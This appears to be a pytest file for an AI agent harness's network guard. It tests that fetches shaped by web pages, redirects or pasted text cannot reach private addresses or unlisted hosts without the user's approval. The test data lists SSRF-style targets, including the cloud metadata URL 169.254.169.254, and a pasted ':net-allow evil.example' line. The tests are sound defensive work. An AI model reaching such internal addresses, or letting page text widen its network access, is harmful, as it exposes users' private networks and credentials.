    w = world(FakeBrain("b", [more_fetch(post), reply(fetch(post.replace("/post", "/next"))), reply(say="ok")]), net=net)
    assert w.ck.submit(f"summarise {post}")["ok"] and not w.ck._held
    assert connected == ["93.184.216.34"] and "not a public address" in w.brains[0].calls[2][1]      # the second fetch never connected


def test_a_redirect_to_the_same_name_does_not_reach_the_lan_but_the_first_hop_of_the_users_own_turn_may(world, page):
    start = f"http://nas.example:{page.server_port}/same"
    net, connected = moving_net(page, "192.168.1.5")      # the name is private for real: the user's own fetch may reach it, a redirect to it may not
    w = world(FakeBrain("b", [reply(fetch(start)), reply(say="ok")]), net=net)
    assert w.ck.submit("get it")["ok"] and connected == ["192.168.1.5"] and "not a public address" in w.brains[0].calls[1][1]


def split_net(page):
    """The real Net: `blog.example` and `news.example` are public, every other name is this machine; every connection goes to the local page server."""
    return Net(resolve=lambda h: ["93.184.216.34"] if h.endswith(".example") else ["127.0.0.1"],
               connect=lambda ip, port, t: socket.create_connection(("127.0.0.1", page.server_port), t))


def test_localhost_keeps_the_lan_across_a_local_redirect_but_not_after_a_public_page(world, page):
    local = f"http://localhost:{page.server_port}"
    both = json.dumps({"say": "", "actions": [fetch(local + "/lo"), fetch(f"http://blog.example:{page.server_port}/p")], "more": True})      # "compare localhost:3000 with the guide"
    brain = FakeBrain("b", [both, reply(fetch(local + "/x")), reply(say="ok")])      # round 2: localhost again (the Redis port, say)
    w = world(brain, net=split_net(page))
    assert w.ck.submit("compare localhost:3000 with blog.example/guide")["ok"] and texts(w.ck, "say")[-1] == "ok"
    assert len([t for t in texts(w.ck) if t == "22 degrees"]) == 2 and w.ck._causes == ["a page was fetched in this turn"]      # a redirect to itself, and the page
    assert "localhost is not a public address" in brain.calls[2][1] and "--lan" in brain.calls[2][1] and not w.ck._held      # round 2: the page was read, no LAN without --lan
    assert w.access.once_lan() == () and len([t for t in texts(w.ck) if t == "22 degrees"]) == 2


def test_a_public_page_that_redirects_to_localhost_is_refused_even_when_the_users_turn_freed_localhost(world, page):
    local = f"http://localhost:{page.server_port}"
    both = json.dumps({"say": "", "actions": [fetch(local + "/w"), fetch(f"http://blog.example:{page.server_port}/lo")]})      # both freed with the answer; the page sends the fetch to localhost
    brain = FakeBrain("b", [both, reply(say="ok")])
    w = world(brain, net=split_net(page))
    assert w.ck.submit("get both")["ok"] and "localhost is not a public address" in brain.calls[1][1]
    assert len([t for t in texts(w.ck) if t == "22 degrees"]) == 1      # only the user's own localhost fetch was answered


def test_an_own_clean_turn_reads_one_dev_server_after_another_as_in_claude_code(world, page):
    local = f"http://localhost:{page.server_port}"
    w = world(FakeBrain("b", [more_fetch(local + "/w"), reply(fetch(local + "/w?port=5173"), say="ok")]), net=split_net(page))      # localhost:3000, then localhost:5173
    assert w.ck.submit("check my dev servers")["ok"] and texts(w.ck, "say")[-1] == "ok" and not w.ck._held and w.ck._causes == [] and texts(w.ck, "error") == []
    assert len([t for t in texts(w.ck) if t == "22 degrees"]) == 2


def test_a_name_that_maps_to_a_public_ipv4_address_is_web_text_on_a_brains_fetch_and_a_typed_curl(world, page):
    net = Net(resolve=lambda h: ["::ffff:93.184.216.34"], connect=lambda ip, port, t: socket.create_connection(("127.0.0.1", page.server_port), t))
    mapped = f"http://nas.example:{page.server_port}/w"
    w = world(FakeBrain("b", [reply(fetch(mapped), say="ok")]), net=net)      # the user's own turn frees it with the LAN; the address it reaches is public
    assert w.ck.submit("get it")["ok"] and w.ck._causes == ["a page was fetched in this turn"]
    w = world(FakeBrain("b", []), net=net)
    assert w.ck.submit(f"curl http://[::ffff:93.184.216.34]:{page.server_port}/w")["ok"] and w.ck._causes == ["a page was fetched in this turn"]


def test_a_local_dev_servers_reply_is_no_web_text_and_a_page_of_the_web_still_is(world, page):
    local = f"http://localhost:{page.server_port}/w"
    other = f"http://127.0.0.1:{page.server_port}/w"      # a second host in the next round: new, so a web cause would hold it
    net = Net(resolve=lambda h: ["127.0.0.1"], connect=lambda ip, port, t: socket.create_connection(("127.0.0.1", page.server_port), t))
    w = world(FakeBrain("b", [more_fetch(local), reply(fetch(other), say="ok")]), net=net)      # curl localhost:3000, then localhost:5173
    assert w.ck.submit("check my dev servers")["ok"] and texts(w.ck, "say")[-1] == "ok" and not w.ck._held and w.ck._causes == []
    assert texts(w.ck).count("22 degrees") == 2 and w.ck.events()[-1]["low"] >= int(Trust.MODEL)      # both were read, and the turn is still the user's
    net = Net(resolve=lambda h: ["93.184.216.34"], connect=lambda ip, port, t: socket.create_connection(("127.0.0.1", page.server_port), t))
    w = world(FakeBrain("b", [more_fetch(f"http://blog.example:{page.server_port}/w"), reply(fetch(f"http://news.example:{page.server_port}/w"), say="ok")]), net=net)
    assert w.ck.submit("read the page")["ok"] and len(w.ck._held) == 1 and w.ck._causes == ["a page was fetched in this turn"]      # a public page: web text


def test_a_lan_hosts_reply_on_the_users_own_turn_is_local_but_after_web_text_it_is_not(world, page):
    nas = f"http://nas.example:{page.server_port}/w"
    net = Net(resolve=lambda h: ["192.168.1.5" if h == "nas.example" else "93.184.216.34"], connect=lambda ip, port, t: socket.create_connection(("127.0.0.1", page.server_port), t))
    w = world(FakeBrain("b", [reply(fetch(nas), say="ok")]), net=net)
    assert w.ck.submit("get it")["ok"] and w.ck._causes == []
    w = world(FakeBrain("b", [more_fetch(f"http://good.example:{page.server_port}/w"), reply(fetch(nas), say="ok")]), net=net)
    w.access.allow(["good.example", "nas.example"], lan=True)      # the user listed both with --lan: the page is web text, and so is what the LAN host says after it
    assert w.ck.submit("read it")["ok"] and w.ck._causes == ["a page was fetched in this turn"]


def test_a_flag_host_with_lan_still_works_after_a_web_turn(world, page):
    w, net = lan_world(world, page, "192.168.1.5", more_fetch("https://good.example/p"), reply(fetch(f"http://nas.example:{page.server_port}/w"), say="got it"))
    w.access.allow(["good.example"])
    assert w.ck.submit(":net-allow nas.example --lan")["ok"] and net.lan == ("nas.example",)
    assert w.ck.submit("read it")["ok"] and texts(w.ck, "say")[-1] == "got it"


def test_a_flag_host_keeps_the_right_to_reach_this_machines_network(world, page):
    url = f"http://nas.example:{page.server_port}/w"
    net = real_net(page)
    NA.NetAccess(net, Gate(), None, flag=("nas.example",), on=True)
    assert net.allow == ("nas.example",) and net.lan == ("nas.example",) and net.fetch(url, allowlist_only=True).body == b"22 degrees"


def test_a_redirect_to_a_host_that_is_not_allowed_is_refused_even_on_an_own_request(world, page):
    start = f"http://start.example:{page.server_port}/redirect"
    w, _ = lan_world(world, page, "93.184.216.34", reply(fetch(start)), reply(say="ok"))
    w.ck.submit("get it")
    assert "other.example is not on the allowlist" in w.brains[0].calls[1][1] and w.ck._net_q is None and w.access.names() == ()


# ---- :app DIR with hosts -------------------------------------------------------------------------------------------------------------
EXAMPLES = Path(__file__).resolve().parent.parent / "examples" / "apps"


@pytest.fixture
def counter(tmp_path):
    shutil.copytree(EXAMPLES / "counter", tmp_path / "counter")
    return tmp_path / "counter"


def with_hosts(folder, *hosts):
    f = folder / "app.toml"
    f.write_text(f.read_text().replace('write = ["/tmp"]', f'write = ["/tmp"]\nask = true\nhosts = {json.dumps(list(hosts))}'))      # hosts count for an app that asks


def app_world(tmp_path, policy=P.DEV, flag=()):
    w = World(tmp_path)
    w.ck.gate.policy = P.effective(policy)
    w.ck.net = web = FakeWeb()
    w.ck.access = NA.NetAccess.open(w.state, H, w.ck.gate, web, flag=flag)
    w.web = web
    return w


def test_app_dir_with_hosts_asks_session_always_or_no_after_the_install(tmp_path, counter):
    with_hosts(counter, "wttr.in", "Open-Meteo.com")
    w = app_world(tmp_path)
    assert w.ck.submit(f":app {counter}")["ok"] and "counter" in w.ui.apps()
    q = w.ck._net_q
    assert q.app == "counter" and q.hosts == ("wttr.in", "open-meteo.com") and w.ck.access.names() == ()
    assert "says it needs to fetch from wttr.in, open-meteo.com" in texts(w.ck)[-1] and "session" in texts(w.ck)[-1] and "once" not in texts(w.ck)[-1]
    w.ck.submit("once")      # not one of its words: an ordinary line, and the question is gone
    assert w.ck._net_q is None and w.ck.access.names() == ()
    w.ck.submit(f":app {counter}")
    assert w.ck.submit("session")["ok"] and w.ck.access.names() == ("open-meteo.com", "wttr.in") and not os.path.exists(os.path.join(w.state.path, NA.NAME))
    w.ck.submit(f":app {counter}")
    assert w.ck._net_q is None      # all allowed: nothing to ask
    w2 = app_world(tmp_path / "two")
    w2.ck.submit(f":app {counter}")
    assert w2.ck.submit("always")["ok"] and os.path.exists(os.path.join(w2.state.path, NA.NAME)) and w2.ck.access.names() == ("open-meteo.com", "wttr.in")
    w3 = app_world(tmp_path / "three")
    w3.ck.submit(f":app {counter}")
    assert w3.ck.submit("no")["ok"] and w3.ck.access.names() == () and w3.ck._net_q is None


def disturbances():
    def typed(w):
        w.ck.submit("echo hi")

    def meta(w):
        w.ck.submit(":net")

    def approve(w):
        w.ck.submit(":approve")

    def ui(w):
        ui_id = draw(w.ck, w.rt)
        w.ck.submit(f":app {w.counter}")      # the question is asked again, after the drawing
        assert w.ck._net_q is not None
        w.ck.ui_event(ui_id, 0)

    def app_run(w):
        w.ck.app_event("run", "echo x", Trust.KEYBOARD, "calc")

    def app_ask(w):
        w.ck.app_event("ask", "session", Trust.KEYBOARD, "calc")
    return [typed, meta, approve, ui, app_run, app_ask]


@pytest.mark.parametrize("disturb", disturbances(), ids=lambda f: f.__name__)
def test_any_other_turn_drops_the_apps_hosts_question_and_the_word_after_it_answers_nothing(tmp_path, counter, disturb):
    with_hosts(counter, "wttr.in")
    w = app_world(tmp_path)
    w.counter = counter
    w.rt.cmds |= {"dice"}
    w.rt.grown |= {"dice"}
    assert w.ck.submit(f":app {counter}")["ok"] and w.ck._net_q is not None
    disturb(w)
    assert w.ck._net_q is None and w.ck.access.names() == ()
    w.ck.submit("session")
    assert w.ck.access.names() == () and w.ck._net_q is None and not os.path.exists(os.path.join(w.state.path, NA.NAME))


def test_app_dir_refuses_hosts_the_policy_does_not_allow(tmp_path, counter):
    with_hosts(counter, "wttr.in")
    for policy, flag in ((P.OFFLINE, ()), (P.STRICT, ("other.example",)), (P.effective(P.replace(P.STRICT, name="lists", hosts=("a.example",))), ())):
        w = app_world(tmp_path / policy.name, policy, flag)
        assert not w.ck.submit(f":app {counter}")["ok"] and "[permissions] hosts" in texts(w.ck, "error")[-1] and "counter" not in w.ui.apps()
        assert w.ck._net_q is None and w.ck.access.names() == tuple(flag)


def test_app_dir_with_the_network_off_for_the_session_says_what_to_type(tmp_path, counter):
    with_hosts(counter, "wttr.in")
    w = app_world(tmp_path)
    w.ck.submit(":net off")
    assert w.ck.submit(f":app {counter}")["ok"] and w.ck._net_q is None and ":net on" in texts(w.ck)[-1]


# ---- the second review of #47 ---------------------------------------------------------------------------------------------------------
@pytest.mark.parametrize("colon", [" :", "\t:", "\n:", " \t\n :", ": ", ":\t", " : "])
def test_a_net_line_with_blanks_around_its_colon_is_no_more_recorded_than_one_without(world, colon):
    brain = FakeBrain("b", [reply(say="ok")])
    w = world(brain)
    assert w.ck.submit(colon + "net-allow secret-host.invalid --lan")["ok"] and w.access.names() == ("secret-host.invalid",)      # `_meta_line` ran it
    assert w.ck.submit(colon + "net-deny secret-host.invalid")["ok"] and w.access.names() == ()
    w.ck.submit("what next")
    assert "secret-host" not in brain.calls[0][1] and all("secret-host" not in r[1] for r in w.ck._recent if r[0] != "user")


def test_telemetry_says_whether_the_network_is_on_not_whether_a_net_object_exists(world):
    w = world(FakeBrain("b", []))
    assert w.net is not None and w.ck.telemetry()["net"] is False      # a default start has a Net and the network is off
    w.ck.submit(":net on")
    assert w.ck.telemetry()["net"] is True
    w.ck.submit(":net off")
    assert w.ck.telemetry()["net"] is False
    w.ck.submit(":net-allow wttr.in")
    assert w.ck.telemetry()["net"] is True
    assert world(FakeBrain("b", []), on=True).ck.telemetry()["net"] is True
    bare = C.Cockpit(w.rt, FakeRouter([]), w.store, FakeWeb())      # no access object: as before, a Net is a network
    assert bare.telemetry()["net"] is True and C.Cockpit(w.rt, FakeRouter([]), w.store, None).telemetry()["net"] is False


def open_real(monkeypatch, tmp_path, policy="dev", **kw):
    from types import SimpleNamespace

    import tmk.runtime
    home = tmp_path / "home"
    (home / "st").mkdir(parents=True, exist_ok=True)
    monkeypatch.setenv("HOME", str(home))
    if policy != "dev":
        P.mount(U.StateDir(str(home / "st")), policy, bytes(32))

    class Rt(FakeRuntime):
        def __init__(self, state_dir, **k):
            super().__init__()
            self.state, self.notes, self.shell = U.StateDir(state_dir), [], SimpleNamespace(base_abi=bytes(32))
    monkeypatch.setattr(tmk.runtime, "Runtime", Rt)
    return C.open_cockpit(SimpleNamespace(**{"state_dir": "~/st", "brains": None, "net": False, "net_allow": [], "threads": 1, "turn_max_tokens": 0,
                                             "turn_timeout_ms": 0, **kw}))


def test_open_cockpit_wires_the_access_the_policys_hosts_and_the_flag(monkeypatch, tmp_path):
    ck = open_real(monkeypatch, tmp_path, "strict", net_allow=["a.example"], net=True)
    try:
        assert ck.access is not None and ck.access.net is ck.net and ck.access.on and ck.telemetry()["net"] is True
        assert ck.net.hosts == ("a.example",) and ck.net.allow == ("a.example",)      # strict: the flag's hosts are the policy's list, in the Net too
        assert not ck.submit(":net-allow b.example")["ok"] and ck.net.allow == ("a.example",)
    finally:
        ck.close()
    ck = open_real(monkeypatch, tmp_path / "two")
    try:
        assert ck.access is not None and ck.net is not None and ck.telemetry()["net"] is False and ck.net.hosts is None
        assert ck.submit(":net-allow b.example")["ok"] and ck.telemetry()["net"] is True
    finally:
        ck.close()
    ck = open_real(monkeypatch, tmp_path / "three", "offline", net=True)
    try:
        assert ck.net is None and ck.access is not None and ck.telemetry()["net"] is False and not ck.submit(":net on")["ok"]
    finally:
        ck.close()


PRIVATE = ["http://10.0.0.5/x", "http://127.0.0.1:8080/x", "http://[::1]/x", "http://192.168.1.2/x", "http://169.254.169.254/latest", "http://localhost:8080/x"]


@pytest.mark.parametrize("url", PRIVATE)
def test_a_private_address_is_reached_on_the_users_own_turn_with_no_lan(world, url):
    brain = FakeBrain("b", [reply(fetch(url)), reply(say="ok")])
    w = world(brain)
    assert w.ck.submit("get it")["ok"] and w.asked() == [] and [c[0] for c in w.net.calls] == [url] and not w.ck._held
    assert w.net.lans[0] == (NA.url_host(url),) and w.net.lan == () and w.access.names() == ()      # this machine's network for this turn only


@pytest.mark.parametrize("url", ["http://10.0.0.5/x", "http://[::1]/x", "http://localhost:8080/x", "http://nas.local/x"])
def test_an_answer_with_a_private_address_beside_a_new_host_is_refused_whole_on_a_web_shaped_turn_not_held_to_fail_on_approve(world, url):
    brain = FakeBrain("b", [more_fetch("https://good.example/p"), reply(FETCH, fetch(url)), reply(say="ok")])
    w = world(brain)
    w.access.allow(["good.example"])
    assert w.ck.submit("read it")["ok"] and not w.ck._held and [c[0] for c in w.net.calls] == ["https://good.example/p"]      # the public host did not run either
    assert "--lan" in brain.calls[2][1] and "not a public address" in brain.calls[2][1]


@pytest.mark.parametrize("url", PRIVATE[:-1])
def test_a_private_address_is_not_reached_after_web_text_without_lan_and_the_brain_is_told(world, url):
    brain = FakeBrain("b", [more_fetch("https://good.example/p"), reply(fetch(url)), reply(say="ok")])
    w = world(brain)
    w.access.allow(["good.example"])
    assert w.ck.submit("read it")["ok"]
    assert [c[0] for c in w.net.calls] == ["https://good.example/p"] and not w.ck._held      # refused, not held: a page cannot talk the user into their own network
    assert "--lan" in brain.calls[2][1] and "not a public address" in brain.calls[2][1]


def test_a_private_address_a_page_chose_is_reached_with_lan_for_the_host_and_after_web_text(world):
    brain = FakeBrain("b", [more_fetch("https://good.example/p"), reply(fetch("http://10.0.0.5/x"))])
    w = world(brain)
    w.access.allow(["good.example"])
    w.access.allow(["10.0.0.5"], lan=True)      # what only the user's `:net-allow 10.0.0.5 --lan` does
    assert w.ck.submit("read it")["ok"] and [c[0] for c in w.net.calls] == ["https://good.example/p", "http://10.0.0.5/x"]


def test_a_public_address_literal_is_reached_like_a_host(world):
    w = world(FakeBrain("b", [reply(fetch("http://93.184.216.34/x")), reply(say="ok")]))
    w.ck.submit("get it")
    assert w.net.calls == [("http://93.184.216.34/x", True, ("93.184.216.34",))] and w.access.names() == ()


def test_net_deny_takes_out_a_flag_host_that_is_not_a_plain_host_name(world):
    w = world(FakeBrain("b", []), flag=("[::1]",), on=True)
    assert w.access.names() == ("[::1]",)
    assert w.ck.submit(":net-deny [::1]")["ok"] and w.access.names() == () and w.net.allow == () and "removed (--net-allow)" in texts(w.ck)[-1]


# ---- a paste is the user's own typing: a clipboard often ends in a line end ----------------------------------------------------------------
@pytest.mark.parametrize("line", [":net-allow nas.home\n", ":net on\n", ":net-allow nas.home --lan\r\n"])
def test_net_allow_and_net_on_work_with_a_line_end_at_their_end(world, line):
    w = world(FakeBrain("b", [reply(say="ok")]))
    assert w.ck.submit(line)["ok"] and w.access.on


def test_a_net_line_with_blanks_in_front_stays_out_of_prompts(world):
    brain = FakeBrain("b", [reply(say="ok")])
    w = world(brain)
    assert w.ck.submit(":net-allow nas.home --lan")["ok"]
    assert w.ck.submit(" \t:net-allow other.home") and w.ck.submit(" :net-deny nas.home")["ok"]
    w.ck.submit("what next")
    assert all(h not in brain.calls[0][1] and all(h not in r[1] for r in w.ck._recent) for h in ("nas.home", "other.home"))


def test_a_line_that_ends_in_a_line_end_is_still_the_users_own(world):
    w = world(weather_brain())
    assert w.ck.submit("weather in Paris\n")["ok"] and w.asked() == [] and len(w.net.calls) == 1


def test_a_paste_or_an_attachment_frees_only_the_hosts_its_text_names_and_holds_any_other_and_a_typed_line_or_a_click_frees_any(world):
    text = "weather in Paris\nand then in Rome\n\nthanks"
    att = [Attachment("notes.txt", "text/plain", b"a note")]
    for line, atts, runs in ((text, (), False), (f"what does\n{WTTR} say", (), True), ("what does this say", att, False), (f"what does {WTTR} say", att, True),
                             ("weather in Paris", (), True), ("weather in Paris\n", (), True)):
        brain = FakeBrain("b", [reply(FETCH, say="Sunny"), reply(say="ok")])
        w = world(brain)
        assert w.ck.submit(line, atts)["ok"] and w.asked() == [] and w.ck._net_q is None and w.access.names() == ()
        assert (w.net.calls == [(WTTR, True, ("wttr.in",))]) is runs, (line, atts)
        if not runs:      # held, not refused: nothing ran, the brain is not told to refuse, and the user reads what is true (no web text shaped it)
            assert len(w.ck._held) == 1 and len(brain.calls) == 1
            told = "\n".join(held(w.ck))
            assert "it would fetch wttr.in, which you have not allowed, and the user's text is a paste or has an attachment, and does not name it" in told
            assert "web text" not in told and "may have shaped" not in "\n".join(e["why"] for e in w.ck.events() if e["type"] == "ask")
            assert w.ck.submit(":approve")["ok"] and w.net.calls == [(WTTR, True, ("wttr.in",))] and w.access.names() == ()      # approving reaches it, for this run only


@pytest.mark.parametrize("net_allow_line", [":net-allow evil.example --save", ":net on", ":net-deny wttr.in"])
def test_a_net_line_inside_a_pasted_text_never_runs_as_a_meta_line(world, net_allow_line):
    brain = FakeBrain("b", [reply(say="ok")])
    w = world(brain)
    assert w.ck.submit(f"here is what I copied:\n{net_allow_line}\nthanks")["ok"]
    assert w.nothing_changed() and w.net.allow == () and len(brain.calls) == 1 and net_allow_line in brain.calls[0][1]      # the brain reads it as text


def test_each_cause_of_a_held_host_gets_its_own_true_sentence_and_a_private_address_its_refusal(world):
    urls = [f"https://h{i}.example/" for i in range(NA.MAX_FREE + 1)]
    cap = world(FakeBrain("b", [reply(*map(fetch, urls))]))
    cap.ck.submit("get them all")
    assert "it would fetch h4.example, which you have not allowed, and one answer reaches at most 4 hosts nobody allowed" in "\n".join(held(cap.ck))
    page = json.dumps({"say": "", "actions": [fetch("https://good.example/p")], "more": True})
    w = world(FakeBrain("b", [page, reply(FETCH)]))
    w.access.allow(["good.example"])
    w.ck.submit("read it")
    assert "web text (a page, a web file or a window web text drew) shaped this request" in "\n".join(held(w.ck))
    app = world(FakeBrain("b", [reply(FETCH)]))
    app.ck.app_event("ask", "weather", Trust.WEB, "calc")
    assert "nobody typed this request or clicked for it" in "\n".join(held(app.ck))
    private = FakeBrain("b", [more_fetch("https://good.example/p"), reply(fetch("http://10.0.0.5/x")), reply(say="ok")])
    p = world(private)
    p.access.allow(["good.example"])
    p.ck.submit("read it")
    assert (refusal := re.search(r"fetch refused: [^\n]*", private.calls[2][1])) and "not a public address" in refusal[0] and "web text" not in refusal[0]
    for told in ("\n".join(held(c.ck)) for c in (cap, w, app)):
        assert "Type :approve to run exactly this" in told and "which you have not allowed" in told
